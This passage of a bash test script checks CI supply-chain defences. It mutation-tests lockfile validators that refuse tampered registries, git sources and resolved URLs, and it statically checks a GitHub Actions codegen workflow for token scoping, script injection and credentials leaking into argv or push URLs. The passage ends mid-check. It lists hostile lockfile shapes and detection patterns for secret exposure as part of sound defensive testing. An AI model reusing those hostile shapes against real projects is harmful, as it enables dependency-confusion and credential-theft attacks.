mutate_content "gained lockfile sources not rejected" impl '[ -z "$gained" ] || reject "' 'true || reject "' 'a Cargo.lock with a new registry'
mutate_content "bun.lock backslash not refused" impl 'if (index($0, "\\")) { rc = 3; exit }' 'if (0) { rc = 3; exit }' 'a bun.lock string written with a JSON escape'
mutate_content "bun.lock odd number of quotes accepted" impl 'if (n > 0 && n % 2 == 0) { rc = 4; exit }' 'if (0) { rc = 4; exit }' 'a bun.lock line with an odd number of quotes'
mutate_content "bun.lock text outside a string accepted" impl 'if (s ~ /[^][{}:,0-9A-Za-z.+ \t-]/) { rc = 5; exit }' 'if (0) { rc = 5; exit }' 'a bun.lock line comment'
mutate_content "bun.lock repeated keys accepted" impl 'dup_keys "$f.json" || { echo "the $lbl file is not JSON, or repeats a key"; return 1; }' 'true' 'a bun.lock repeating a key'
mutate_content "bun.lock other top-level keys unchecked" impl '| if length > 0 then "top-level keys other than workspaces and packages changed: \(join(", "))" else empty end),' '| empty),' 'a bun.lock gaining'
mutate_content "bun.lock lockfileVersion shape unchecked" impl '| select((($b[$k] | type) == "number" and ($b[$k] | tostring | test("^[0-9]{1,4}$"))) | not) | "\($k) is not a small whole number"),' '| empty),' 'a bun.lock lockfileVersion that is huge'
mutate_content "bun.lock workspace set unchecked" impl 'elif ($aw | keys) != ($bw | keys) then "a workspace was added or removed"' 'elif false then "a workspace was added or removed"' 'a bun.lock gaining a workspace'
mutate_content "bun.lock workspace fields unchecked" impl 'else "workspace \($w | tojson) field \($f) changed" end)' 'else empty end)' 'a bun.lock workspace gaining a bin field'
mutate_content "bun.lock workspace name pattern off" impl '$v | test("^(@[0-9A-Za-z._-]+/)?[0-9A-Za-z._-]+$")' '$v | test(".")' 'a bun.lock workspace name that is a path'
mutate_content "bun.lock workspace ranges unchecked" impl 'select((($xm | has($d)) and $xm[$d] == $s) or ($s | spec) | not)' 'select(false)' 'a bun.lock workspace range that is an archive name'
mutate_content "bun.lock registry field not required empty" impl 'and .[1] == "" and (.[2] | type) == "object"' 'and (.[2] | type) == "object"' 'a bun.lock tuple naming a registry word'
mutate_content "bun.lock registry tuple arity unchecked" impl 'type == "array" and length == 4' 'type == "array" and length >= 4' 'a bun.lock registry tuple with five elements'
mutate_content "bun.lock integrity shape unchecked" impl '.[3] | type == "string" and test("^[A-Za-z0-9+/=_-]+$")' '.[3] | type == "string"' 'a bun.lock registry tuple whose last element is not a hash'
mutate_content "bun.lock resolution not required to be a plain version" impl '@[0-9]+\\.[0-9]+\\.[0-9]+(-[0-9A-Za-z.-]+)?(\\+[0-9A-Za-z.-]+)?$"))' '@[^@]+$"))' 'a bun.lock resolution in owner/repo#ref form'
mutate_content "bun.lock git fragment shape unchecked" impl 'test("^[^#]+#[0-9A-Za-z._-]+$"))' 'test("^[^#]+#.+$"))' 'a bun.lock git fragment with a slash'
mutate_content "bun.lock git source may be repointed" impl 'and (.[0] | sub("#.*$"; "")) == ($was[0] | sub("#.*$"; ""))' '' 'a bun.lock git source repointed'
mutate_content "bun.lock git tuple element types unchecked" impl 'and ([., $was] | transpose | all(.[]; (.[0] | type) == (.[1] | type)))' '' 'a bun.lock git tuple changing an element type'
mutate_content "bun.lock git tuple ids unchecked" impl 'or test("^[A-Za-z0-9][A-Za-z0-9._-]*$")))' 'or test(".")))' 'a bun.lock git tuple with a slash in the id'
mutate_content "package-lock.json dependency maps unchecked" impl 'select((($bm | has($d)) and $bm[$d] == $s) or ($s | spec) | not)' 'select(false)' 'a package-lock.json dependency map naming owner/repo'
mutate_content "package-lock.json packages object not required" impl 'if ($n[0].packages | type) != "object" then "it has no packages object"' 'if false then "it has no packages object"' 'a package-lock.json with its packages object deleted'
mutate_content "package-lock.json registry prefix group greedy" impl '(?:/[^?#\\\\]*?)??)/(?:@' '(?:/[^?#\\\\]*?)?)/(?:@' 'rejected the benign patch'
mutate_content "package-lock.json resolved name segment loose" impl '[^/?#%\\s\\\\.@][^/?#%\\s\\\\]*/-/(?!\\.{1,2}$)[^/?#%\\s\\\\]+$")' '[^/?#]+/-/[^/?#]+$")' 'a package-lock.json resolved with a dot-dot name'
mutate_content "package-lock.json resolved file segment allows a backslash" impl '/-/(?!\\.{1,2}$)[^/?#%\\s\\\\]+$' '/-/(?!\\.{1,2}$)[^/?#%\\s]+$' 'a package-lock.json resolved with backslashes in the file segment'
mutate_content "package-lock.json resolved name segment allows a backslash" impl '/)?[^/?#%\\s\\\\.@][^/?#%\\s\\\\]*/-/' '/)?[^/?#%\\s.@][^/?#%\\s]*/-/' 'a package-lock.json resolved with a backslash in the name segment'
mutate_content "package-lock.json resolved scope segment allows a backslash" impl '(?:@[^/?#%\\s\\\\.][^/?#%\\s\\\\]*/)?' '(?:@[^/?#%\\s.][^/?#%\\s]*/)?' 'a package-lock.json resolved with a backslash in the scope segment'
mutate_content "package-lock.json resolved file segment may be . or .." impl '/-/(?!\\.{1,2}$)' '/-/' 'a package-lock.json resolved with a single dot as the file'
mutate_content "bun.lock git tuple arity unchecked" impl 'and length == ($was | length) and length >= 2' 'and length >= 2' 'a bun.lock git tuple gaining a trailing null'
mutate_content "bun.lock workspace version pattern off" impl '($v | test("^[0-9A-Za-z.+-]*$"))' '($v | test("."))' 'a bun.lock workspace version that is not a version'
mutate_content "bun.lock packages object not required" impl 'if ($b.packages | type) != "object" then "packages is not an object"' 'if false then "packages is not an object"' 'a bun.lock packages that is not an object'
mutate_content "bun.lock workspaces object not required" impl 'if ($aw | type) != "object" or ($bw | type) != "object" then "workspaces is not an object"' 'if false then "workspaces is not an object"' 'a bun.lock workspaces that is not an object'
mutate_content "archive suffixes not refused" impl ' and (test("\\.(tgz|tar|tar\\.gz)$"; "i") | not)' '' 'a package.json range ending'
mutate_content "archive suffix test case sensitive" impl '(tgz|tar|tar\\.gz)$"; "i")' '(tgz|tar|tar\\.gz)$")' 'a package.json range ending .TGZ'
mutate_content "only the .tgz suffix refused" impl '(tgz|tar|tar\\.gz)$"; "i")' '(tgz)$"; "i")' 'a package.json range ending .tar'
mutate_content "Cargo.lock query stripped from the source" impl $'sed -E \'s/#.*$//; s/"$//\'' $'sed -E \'s/[#?].*$//; s/"$//\'' 'a Cargo.lock git source whose query changed'
mutate_content "package-lock.json resolved allow-list not enforced" impl '|| reject "$path has a resolved value outside the base lockfile' '|| true # "' 'a package-lock.json resolved in owner/repo form'
mutate_content "package-lock.json any registry-shaped resolved allowed" impl 'pre as $p | $p != null and ($opre | any(. == $p))' 'pre as $p | $p != null' 'a package-lock.json resolved under a registry path the base lacks'
mutate_content "package-lock.json base-verbatim resolved values wildcarded" impl '(. as $r | ($oset | any(. == $r))' '(. as $r | true' 'a package-lock.json link entry the base lacks'
mutate_content "package-lock.json lost resolved value not refused" impl 'select((.value | type) == "object" and (.value | has("resolved") | not))' 'select(false)' 'a package-lock.json entry that loses its resolved value'
mutate_content "package-lock.json lockfileVersion shape not enforced" impl '[[ $v =~ ^[0-9]{1,4}$ ]] || return 1' 'true' 'a package-lock.json lockfileVersion that is not an integer'
mutate_content "package-lock.json pre-2 lockfile allowed" impl ' || [ "$new_v" -lt 2 ]' '' 'a version 1 lockfile staying at version 1'
mutate_content "package-lock.json slash-only version values unchecked" impl 'select(test("[:/]"))' 'select(test("[:]"))' 'a package-lock.json version holding a slash and no colon'
mutate_content "NUL byte not refused" impl $'[ "$(tr -d \'\\000\' < "$tmp/new" | wc -c)" -eq "$(wc -c < "$tmp/new")" ] || reject "$path contains a NUL byte"' 'true' 'a bun.lock with a NUL byte hiding an escaped registry'
mutate_content "duplicate manifest keys not refused" impl 'dup_keys "$tmp/new" || reject "$path repeats a key (or cannot be read), and JSON readers disagree about which copy wins"' 'true' 'a duplicate scripts key placed before the base one'
mutate_content "a leading dot read as a version range" impl ' and (test("^\\.") | not)' '' 'a dependency set to a parent link'
mutate_content "workspaces catalog not named in the rejection" impl '(a workspaces.catalog rewrite is refused here)' '(workspaces changed)' 'a workspaces catalog change'
mutate_content "package-lock.json older lockfileVersion allowed" impl 'if [ "$new_v" -lt "$old_v" ] || [ "$new_v" -lt 2 ]; then' 'if false; then' 'a package-lock.json downgraded to lockfileVersion 1 with a URL as a version'
mutate_content "package-lock.json version and from values unchecked" impl $'jq -r \'[.. | objects | (.version?, .from?) | strings | select(test("[:/]")) | "value:" + .] | .[]\' "$2"' 'true' 'a package-lock.json version holding a URL'
mutate_content "package-lock.json from values unchecked" impl '(.version?, .from?)' '(.version?)' 'a package-lock.json from value holding a github source'
mutate_content "pubspec.lock line shapes not enforced" impl '|| reject "$path adds a line pub does not write: $why"' '|| true' 'a pubspec.lock url written with YAML escapes'
mutate_content "pubspec.lock unquoted sha256 refused" impl '      sha256: "?[0-9a-f]+"?|' '      sha256: "[0-9a-f]+"|' 'versions bumped as real bun, npm, cargo and pub files'
mutate_content "Cargo.lock line shapes not enforced" impl '|| reject "$path adds a line its tool does not write: $why"' '|| true' 'a Cargo.lock source with no spaces'
mutate_content "Cargo.lock dependency entries refused" impl '|\]| "[A-Za-z0-9_.-]+(' '|\]| "NEVER(' 'versions bumped as real bun, npm, cargo and pub files'
mutate "plain bun update on a workspace root" impl '(cd "./$rel" && bun update --recursive --ignore-scripts)' '(cd "./$rel" && bun update --ignore-scripts)'
mutate "PR step on the built-in token" impl  "$APP" 'GH_TOKEN: ${{ github.token }}'
mutate "built-in token granted write" impl   $'permissions:\n  contents: read\n\njobs:' $'permissions:\n  contents: write\n\njobs:'
mutate "caller drops checks: read"   trigger $'  checks: read # a called workflow\'s permissions cannot exceed this caller\'s:\n' '' 'requests checks: read'
mutate "caller drops statuses: read" trigger $'  statuses: read # the impl\'s all-checks gate (impl version 12) needs both\n' '' 'requests statuses: read'
mutate "caller drops pull-requests: read" trigger $'  pull-requests: read\n  checks' $'  checks' 'requests pull-requests: read'
mutate "open-pr drops pull-requests: read" impl $'      pull-requests: read # the gate reads the PR\'s head (a private repo 404s without it)\n' '' "lack pull-requests: read"
mutate "merge method flag"           impl    'gh pr merge --auto --match-head-commit "$GATE_SHA" "$PR_URL"' 'gh pr merge --auto --squash --match-head-commit "$GATE_SHA" "$PR_URL"'
mutate "enqueue arm unbound"         impl    'gh pr merge --auto --match-head-commit "$GATE_SHA" "$PR_URL"' 'gh pr merge --auto "$PR_URL"'
mutate "parser ignores U+2502"       impl    's/\x1b\[[0-9;]*m//g; s/\xe2\x94\x82/|/g' 's/\x1b\[[0-9;]*m//g'
mutate "report waits on a change"    impl    $'      - name: Report exact pins (bun and npm lanes)\n' $'      - name: Report exact pins (bun and npm lanes)\n        if: ${{ steps.patch.outputs.changed == \'true\' }}\n'
mutate "pub/cargo report waits on a change" impl $'      - name: Report exact pins (pub and cargo lanes)\n' $'      - name: Report exact pins (pub and cargo lanes)\n        if: ${{ steps.patch.outputs.changed == \'true\' }}\n'
mutate "pub/cargo report replaces pins.md" impl 'cat "$section" >> "$report"' 'cat "$section" > "$report"'
mutate "pub/cargo report skips the summary" impl 'cat "$section" >> "$GITHUB_STEP_SUMMARY"' 'true'
mutate "cargo takes the first search line" impl '$1 == n && $2 == "="' '$2 == "="'
mutate "cargo caret range counted as a pin" impl 'test("^=[0-9]+\\.[0-9]+\\.[0-9]+([-+][0-9A-Za-z.+-]*)?$"))
                   | "\($m)' 'test("^[=^]?[0-9]+\\.[0-9]+\\.[0-9]+([-+][0-9A-Za-z.+-]*)?$"))
                   | "\($m)'
mutate "cargo path dependency looked up" impl '| select((.source // "") | test("crates\\.io-index"))' '| select(true)'
mutate "pub range counted as a pin" impl '*:[[:space:]]*["\047]?[0-9]+' '*:[[:space:]]*[\^"\047]*[0-9]+'
mutate "failed flutter read as current" impl 'unevaluated+="$manifest (flutter pub outdated output not recognised)"$'"'"'\n'"'"'; continue' 'checked=$((checked + 1)); continue'
mutate "unsearchable crate read as current" impl 'unevaluated+="$manifest ($name: no latest version from cargo search)"$'"'"'\n'"'"'; lane_ok=0; continue' 'continue'
mutate "cargo search failure kills the step" impl 'newest="$(cargo_latest "$name" || true)"' 'newest="$(cargo_latest "$name")"'
mutate "cargo search status ignored" impl 'res="$(cargo search "$1" --limit 10 2>/dev/null)" || return 1' 'res="$(cargo search "$1" --limit 10 2>/dev/null || true)"'
mutate "no lane still writes a section" impl '[ "$wanted" -eq 1 ] || exit 0' 'true'
mutate "bun/npm heading reworded" impl 'echo "### Exact pins (bun and npm lanes)"' 'echo "### Exact pins (bun, npm, pub and cargo lanes)"'
mutate "bun/npm sentence reworded" impl 'No bun or npm lane declares an exact pin.' 'No bun or npm lane declares an exact pin in this repo.'
mutate "not-reported claim returns" impl '# do the same in a second section of their own (version 4).' '# exact pins are not reported in this version.'
mutate "pub/cargo report after the mint" impl $'      - name: Report exact pins (pub and cargo lanes)\n' $'      - name: Mint GitHub App token\n        uses: actions/create-github-app-token@64ab729a6294000f5aa4a4bc0b73d1f32bc45510 # v3.3.0\n        with:\n          client-id: ${{ secrets.PLATFORM_WRITER_APP_CLIENT_ID }}\n          private-key: ${{ secrets.PLATFORM_WRITER_APP_PRIVATE_KEY }}\n\n      - name: Report exact pins (pub and cargo lanes)\n'

mutate "holds report waits on a change" impl $'      - name: Report bare ignore holds\n' $'      - name: Report bare ignore holds\n        if: ${{ steps.patch.outputs.changed == \'true\' }}\n'
mutate "holds report after the mint" impl $'      - name: Report bare ignore holds\n' $'      - name: Mint GitHub App token\n        uses: actions/create-github-app-token@64ab729a6294000f5aa4a4bc0b73d1f32bc45510 # v3.3.0\n        with:\n          client-id: ${{ secrets.PLATFORM_WRITER_APP_CLIENT_ID }}\n          private-key: ${{ secrets.PLATFORM_WRITER_APP_PRIVATE_KEY }}\n\n      - name: Report bare ignore holds\n'
mutate "a limited hold counted as bare" impl '$4 ~ /^dependency-name:[^;]+$/ { print $1 "\t" $2 "\t" substr($4, 17) }' '$4 ~ /^dependency-name:/ { n = substr($4, 17); sub(/;.*/, "", n); print $1 "\t" $2 "\t" n }'
mutate "holds baked in, not read at run time" impl 'if [ -f .github/dependabot.yml ]; then' 'if false; then'
mutate "parser hand-copied into the step" impl '{{IGNORE_RULES_AWK}}' 'function trim(s) { return s } { next }'
mutate "unsupported ecosystem read as current" impl $'Could not evaluate (no lookup for $eco)"$\'\\n\'; continue ;;' $'"$\'\\n\'; continue ;;'
mutate "hold with no refreshed lane read as current" impl $'Could not evaluate (no $eco lane at $dir is refreshed here)"$\'\\n\'; continue ;;' $'x"$\'\\n\'; continue ;;'
mutate "failed bun/npm/pub lookup read as current" impl 'if [ -e "$cache/$key.err" ]; then why="$(cat "$cache/$key.err")"; break; fi' 'if [ -e "$cache/$key.err" ]; then continue; fi'
mutate "failed cargo lookup read as current" impl $'unevaluated+="- \\`$lane\\` \\`$name\\`: Could not evaluate ($(cat "$cache/$key.err"))"$\'\\n\'; continue' 'checked=$((checked + 1)); continue'
mutate "stale cargo hold never listed" impl 'if [ "$newest" != "$resolved" ]; then
                behind+=' 'if false; then
                behind+='
mutate "stale bun/npm/pub hold never listed" impl 'if [ -n "$newest" ] && [ "$newest" != "$resolved" ]; then
                rows+=' 'if false; then
                rows+='
mutate "holds deduped by rule id, not by directory" impl $'| awk -F\'\\t\' \'$4 ~ /^dependency-name:[^;]+$/ { print' $'| awk -F\'\\t\' \'!seen[$3]++ && $4 ~ /^dependency-name:[^;]+$/ { print'
mutate "absent package read as current" impl $'not a dependency of this lane)"$\'\\n\'; continue' $'x"$\'\\n\'; checked=$((checked + 1)); continue'
mutate "workspace member looked up in the lane directory" impl 'while IFS= read -r mdir; do
              lookup' 'while IFS= read -r mdir; do
              mdir="${lrel:-.}"
              lookup'
mutate "npm entry with no current listed as unknown" impl '($v.current // "")' '($v.current // "unknown")'
mutate "npm exit status trusted" impl 'npm outdated --json 2>/dev/null </dev/null)" || true' 'npm outdated --json 2>/dev/null </dev/null)"'
mutate "unparseable npm read as current" impl 'echo "npm outdated output not recognised" > "$cache/$key.err"' 'true'
mutate "pub hold behind never listed" impl '| select(.current.version == null or .latest.version != .current.version)' '| select(false)'
mutate "pub entry with no current read as current" impl '| select(.latest.version != null)
' '| select(.latest.version != null and .current.version != null)
'
mutate "npm error envelope read as current" impl 'if jq -e '\''type == "object" and (.error | type == "object" and (has("code") or has("summary")) and (has("latest") | not))'\'' <<<"$out" >/dev/null 2>&1; then' 'if false; then'
mutate "bun peer/optional suffix kept" impl 'sub(/ \((dev|peer|optional)\)$/, "", $2)' 'sub(/ \(dev\)$/, "", $2)'
mutate "unparseable pub read as current" impl 'echo "flutter pub outdated output not recognised" > "$cache/$key.err"' 'true'
mutate "empty npm output read as current in the exact-pin report" impl $'unevaluated+="$manifest (npm outdated produced no output)"$\'\\n\'; continue' $'out=\'{}\''
mutate "empty npm output read as current" impl $'echo "npm outdated produced no output" > "$cache/$key.err"; return 0' $'out=\'{}\''
mutate "name pattern looked up as a package" impl $'Could not evaluate (a name pattern, not a package)"$\'\\n\'; continue' $'x"$\'\\n\'; continue'
mutate "crate missing from Cargo.lock read as current" impl $'Could not evaluate (not in Cargo.lock)"$\'\\n\'; continue' $'x"$\'\\n\'; checked=$((checked + 1)); continue'
mutate "duplicate crate compared with its first copy" impl '"$cache/$key.direct" | sort -u)"' '"$cache/$key.meta" | sort -u | head -n1)"'
mutate "ambiguous duplicate crate compared anyway" impl '-ne 1 ]; then' '-lt 0 ]; then'
if [ "$(id -u)" -ne 0 ]; then
    mutate "unreadable ignore: file read as no holds" impl $'holds=""; unevaluated+="- \\`.github/dependabot.yml\\`: Could not evaluate (its ignore: rules could not be read)"$\'\\n\'' 'holds=""'
else
    [ "$MUT_SHARD" -ne 0 ] || echo "skipped as root: mutation (unreadable ignore: file read as no holds), its fixture cannot run (root reads any file)"
fi
mutate "holds heading reworded" impl 'echo "### Bare ignore: holds"' 'echo "### Bare ignores"'
mutate "holds report skips the summary" impl '          cat "$section" >> "$report"
          cat "$section" >> "$GITHUB_STEP_SUMMARY"

      # The ONLY' '          cat "$section" >> "$report"

      # The ONLY'

# ===================================================================================
# 13. THE CODEGEN WORKFLOW (deps-cadence-codegen.template.yml, #519)
# ===================================================================================
# Opt-in third workflow: regenerates a repo's COMMITTED generated code on the
# cadence PR when the refresh moved a generator. It keeps the #514/#517 split
# (regen runs repo and package code with no secret; push runs none, validates
# the untrusted patch BEFORE minting the token, and keeps the token out of
# argv, hooks and global git config) and adds a REVIEW RULE, because the
# allowed paths ARE app code and the cadence PR otherwise auto-merges unseen:
#
#   - auto-mergeable only if EVERY changed line is exactly empty, judged on a
#     plain `--unified=0` diff. NEVER `-w` / `--ignore-blank-lines`: `-w`
#     ignores whitespace inside a line, so a changed string literal (a GraphQL
#     document, a URL) would pass as cosmetic. velovate's first version used it
#     and a review caught it, so a case here builds that exact bypass and shows
#     `git diff -w` calling it empty while the classifier calls it substantive.
#   - anything else (spaces- or tab-only lines, CR/CRLF, reorders, mode
#     changes, `\ No newline`, binary headers, an empty or malformed diff, an
#     error, any value that is not an explicit "false") is SUBSTANTIVE:
#     auto-merge is disabled and the PR dequeued BEFORE the push, nothing is
#     pushed if the re-read PR state is still armed or queued, then one PR
#     comment asks for a human review.
#
# Static rules (cg_static) read the template; executed rules (cg_exec) EXTRACT
# each block between its `# BEGIN <name>` / `# END <name>` markers and run it,
# so they test the code CI runs and not a copy of it:
#   validate-codegen-patch  hostile patches, each asserted by its rejection
#                           reason: workflow, lockfile and manifest edits, an
#                           app-source edit outside the globs, create, delete,
#                           rename, mode change, binary hunk, symlink, a
#                           look-alike directory, an odd path, a non-cadence
#                           branch, the loop breaker, an empty artifact; the
#                           deny list holding when the globs are widened; and
#                           a deep file matching `**/` (which an unquoted glob
#                           expansion would break).
#   glob-to-re              the one function the push job and render-cadence.sh
#                           both run.
#   classify-codegen-diff   the review rule above.
#   push-codegen            against a stubbed `gh` and a local bare remote:
#                           disarm-before-push, a failed disarm pushes nothing,
#                           an unarmed non-substantive push leaves auto-merge.
# Also pinned: every git call in the push job, and in the impl's open-pr job,
# passes the hook-disabling `nohooks` (the impl's `git ls-files -s` was the one
# that did not, found in review of #519), and the codegen workflow's toolchain
# reader steps are byte-identical to the impl's (render-cadence.sh validates a
# pin by running the impl's reader).
CODEGEN="$TPL_DIR/deps-cadence-codegen.template.yml"
CGW="$WORK/cg"; mkdir -p "$CGW"
# The test repos must not inherit this machine's git config: a global
# core.autocrlf would normalise the CR cases away before they are classified.
export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null

CG_BOT="sassydog-platform-writer[bot]"

# all_run_bodies <file> — every `run: |` body, dedented.
all_run_bodies() {
    awk '
        /^        run: \|$/ { body = 1; next }
        body && /^[[:space:]]*$/ { print ""; next }
        body && !/^          / { body = 0 }
        body { sub(/^          /, ""); print }' "$1"
}

# bare_git <text> — `git <subcommand>` calls that do not pass `nohooks` or -c.
# `git config` is exempt (it writes the identity and runs nothing). A quoted
# word after "git" in an error message is prose, not a call.
bare_git() {
    grep -oE "(^|[^[:alnum:]_.\"'/-])git [a-z][a-z-]*" <<<"$1" | sed -E 's/^[^g]*//' | grep -vE '^git config$' || true
}

# if_block <file> <job> — the job's `if:` expression (a folded scalar).
if_block() {
    job_block "$1" "$2" | awk '
        /^    if: / { f = 1; print; next }
        f && /^      / { print; next }
        f { exit }'
}

cg_static() { # <codegen template> <impl template>
    local tpl="$1" impl="$2" rc=0 c jr jp frag mint_ln val_ln cls_ln n u blocks bodies out
    c="$(code "$tpl")"
    jr="$(job_block "$tpl" regen | grep -vE '^[[:space:]]*#')"
    jp="$(job_block "$tpl" push | grep -vE '^[[:space:]]*#')"
    if [ -z "$jr" ] || [ -z "$jp" ]; then echo "could not slice the regen and push jobs (renamed?)"; return 1; fi
    out="$(builtin_cache_violations "$tpl" 2 2)" || {
        while IFS= read -r u; do echo "codegen: built-in cache not disabled ($u)"; done <<<"$out"
        rc=1
    }

    # Trigger: pull_request only, never pull_request_target, never a schedule.
    grep -qE '^  pull_request:$' <<<"$c" || { echo "the codegen workflow is not triggered by pull_request"; rc=1; }
    if grep -qE 'pull_request_target|workflow_run|^  schedule:|workflow_dispatch' <<<"$c"; then
        echo "the codegen workflow has a trigger other than pull_request (pull_request_target runs with secrets on fork code)"; rc=1
    fi

    # The gate, repeated on EVERY job; the sender gate on the job holding the token.
    local gate_r gate_p
    gate_r="$(if_block "$tpl" regen)"; gate_p="$(if_block "$tpl" push)"
    for frag in "github.event.pull_request.user.login == '$CG_BOT'" \
                "startsWith(github.event.pull_request.head.ref, 'chore/deps-')" \
                "github.event.pull_request.head.repo.full_name == github.repository"; do
        grep -qF -- "$frag" <<<"$gate_r" || { echo "regen's gate lacks: $frag"; rc=1; }
        grep -qF -- "$frag" <<<"$gate_p" || { echo "push's gate lacks: $frag"; rc=1; }
    done
    grep -qF -- "github.event.sender.login == '$CG_BOT'" <<<"$gate_p" \
        || { echo "push's gate lacks the sender check (a human push would be committed under the App's name)"; rc=1; }
    grep -qF -- "needs.regen.outputs.changed == 'true'" <<<"$gate_p" || { echo "push runs when regen found nothing"; rc=1; }

    # regen: package code, so no secret and no App token, hosted, read-only.
    if grep -qE 'secrets\.|create-github-app-token|app_token' <<<"$jr"; then
        echo "the regen job references a secret or the App token; it runs the repo's generator and must hold neither"; rc=1
    fi
    grep -qE '^    runs-on: ubuntu-latest$' <<<"$jr" && grep -qE '^    runs-on: ubuntu-latest$' <<<"$jp" \
        || { echo "regen and push must run on ubuntu-latest (ephemeral, GitHub-hosted)"; rc=1; }
    if grep -qE 'self-hosted|\{\{RUNNER\}\}' <<<"$c"; then echo "the codegen workflow names a self-hosted runner"; rc=1; fi

    # One credential, minted once, in push, after the patch is validated and classified.
    if [ "$(grep -cE 'actions/create-github-app-token@' <<<"$c")" -ne 1 ] || ! grep -qE 'actions/create-github-app-token@' <<<"$jp"; then
        echo "the App token must be minted exactly once, in push"; rc=1
    fi
    mint_ln="$(grep -n 'actions/create-github-app-token@' "$tpl" | head -1 | cut -d: -f1)"
    val_ln="$(grep -n '^      - name: Validate and apply the codegen patch$' "$tpl" | head -1 | cut -d: -f1)"
    cls_ln="$(grep -n '^      - name: Classify the regenerated diff$' "$tpl" | head -1 | cut -d: -f1)"
    if [ -z "$mint_ln" ] || [ -z "$val_ln" ] || [ -z "$cls_ln" ] || [ "$mint_ln" -lt "$val_ln" ] || [ "$mint_ln" -lt "$cls_ln" ]; then
        echo "the App token is minted before the patch is validated and classified (or a step was renamed)"; rc=1
    fi
    local mint
    mint="$(step_block "$tpl" "Mint GitHub App token")"
    grep -qE '^          permission-contents: write$' <<<"$mint" && grep -qE '^          permission-pull-requests: write$' <<<"$mint" \
        || { echo "the mint does not request exactly contents and pull-requests write"; rc=1; }
    grep -qE '^          repositories: ' <<<"$mint" || { echo "the mint is not scoped to this repository (repositories:)"; rc=1; }
    if [ "$(grep -cE '^          permission-' <<<"$mint")" -ne 2 ]; then echo "the mint requests a permission beyond contents and pull-requests"; rc=1; fi
    local used
    used="$(grep -oE 'secrets\.[A-Za-z_][A-Za-z0-9_]*' <<<"$c" | sort -u)"
    if grep -vqxE 'secrets\.PLATFORM_WRITER_APP_(CLIENT_ID|PRIVATE_KEY)' <<<"$used"; then
        echo "the codegen workflow reads a secret other than the two App credentials: $(tr '\n' ' ' <<<"$used")"; rc=1
    fi
    if grep -qE 'GITHUB_TOKEN|github\.token' <<<"$c"; then echo "the codegen workflow reads the built-in token (no fallback credential)"; rc=1; fi
    if grep -qE '^[[:space:]]*(contents|pull-requests|issues|actions|id-token|packages|checks|statuses|deployments|security-events|pages|discussions|attestations):[[:space:]]*write' <<<"$c"; then
        echo "the built-in token is granted write"; rc=1
    fi
    while IFS= read -r frag; do
        [ -n "$frag" ] || continue
        [[ "$frag" =~ ^[[:space:]]*GH_TOKEN:[[:space:]]*\$\{\{[[:space:]]*steps\.app_token\.outputs\.token[[:space:]]*\}\}[[:space:]]*$ ]] \
            || { echo "GH_TOKEN is not exactly the minted App token: $frag"; rc=1; }
    done < <(grep -E '^[[:space:]]*GH_TOKEN:' <<<"$c")
    if grep -qE 'continue-on-error' <<<"$c"; then echo "continue-on-error in the codegen workflow"; rc=1; fi

    # push runs nothing but git, gh, awk and three actions.
    while IFS= read -r u; do
        [ -n "$u" ] || continue
        case "$u" in
            actions/checkout@*|actions/download-artifact@*|actions/create-github-app-token@*) ;;
            *) echo "push uses '$u'; it may use only checkout, download-artifact and the token action"; rc=1 ;;
        esac
    done < <(sed -nE 's/^[[:space:]]*(- )?uses:[[:space:]]*([^[:space:]]+).*/\2/p' <<<"$jp")
    if grep -qE '(^|[;&|({[:space:]])(bun|bunx|npm|npx|yarn|pnpm|node|flutter|dart|cargo|rustup|pod|make|python3?|pip3?|perl|ruby)([[:space:]]|$)' <<<"$jp"; then
        echo "push runs a package manager or interpreter: $(grep -E '(^|[;&|({[:space:]])(bun|bunx|npm|npx|yarn|pnpm|node|flutter|dart|cargo|rustup|pod|make|python3?|pip3?|perl|ruby)([[:space:]]|$)' <<<"$jp" | head -1 | tr -s ' ')"; rc=1
    fi
    # Checkout never persists credentials into .git/config.
    n="$(grep -cE 'actions/checkout@' <<<"$c")"
    if [ "$n" -lt 2 ] || [ "$(grep -cE '^          persist-credentials: false$' <<<"$c")" -ne "$n" ]; then
        echo "every checkout must set persist-credentials: false"; rc=1
    fi
    # Untrusted event values reach a shell only through env:, never by interpolation.
    bodies="$(all_run_bodies "$tpl")"
    if grep -qF '${{' <<<"$bodies"; then
        echo "a run: body interpolates a \${{ }} expression (script injection); pass it through env:"; rc=1
    fi
    grep -qE '^  group: deps-cadence-codegen-\$\{\{ github\.event\.pull_request\.number \}\}$' <<<"$c" \
        && grep -qE '^  cancel-in-progress: false$' <<<"$c" \
        || { echo "one run per PR at a time (concurrency group by PR number, no cancel)"; rc=1; }

    # The push-job blocks.
    blocks="$CGW/static-blocks.sh"
    : > "$blocks"
    for n in validate-codegen-patch classify-codegen-diff push-codegen; do
        if ! cg_blk "$tpl" "$n" "$CGW/s-$n.sh"; then echo "could not extract the $n block"; rc=1; continue; fi
        grep -vE '^[[:space:]]*#' "$CGW/s-$n.sh" >> "$blocks"
    done
    local bg
    bg="$(bare_git "$(cat "$blocks")")"
    [ -z "$bg" ] || { echo "push-job git call(s) without nohooks (a hook inherits the step's environment): $(tr '\n' ';' <<<"$bg")"; rc=1; }
    bg="$(bare_git "$(job_block "$impl" open-pr | grep -vE '^[[:space:]]*#')")"
    [ -z "$bg" ] || { echo "the impl's open-pr job has git call(s) without nohooks: $(tr '\n' ';' <<<"$bg")"; rc=1; }

    # Token handling in the push block: one-shot env-reading helper, never argv or a URL.
    local pushblk classblk valblk
    pushblk="$(grep -vE '^[[:space:]]*#' "$CGW/s-push-codegen.sh" 2>/dev/null)"
    classblk="$(grep -vE '^[[:space:]]*#' "$CGW/s-classify-codegen-diff.sh" 2>/dev/null)"
    valblk="$(grep -vE '^[[:space:]]*#' "$CGW/s-validate-codegen-patch.sh" 2>/dev/null)"
    grep -qF -- "-c 'credential.helper=!f() { echo username=x-access-token; echo \"password=\$GH_TOKEN\"; }; f'" <<<"$pushblk" \
        && grep -qF -- '-c credential.helper= \' <<<"$pushblk" \
        || { echo "the push does not use the single-quoted env-reading credential helper (after clearing any other)"; rc=1; }
    if grep -qE 'x-access-token:|@github\.com|GH_TOKEN[^"]*@' <<<"$pushblk"; then echo "the token is in a push URL or argv"; rc=1; fi
    grep -qF 'export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null' <<<"$pushblk" \
        && grep -qF 'export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null' <<<"$valblk" \
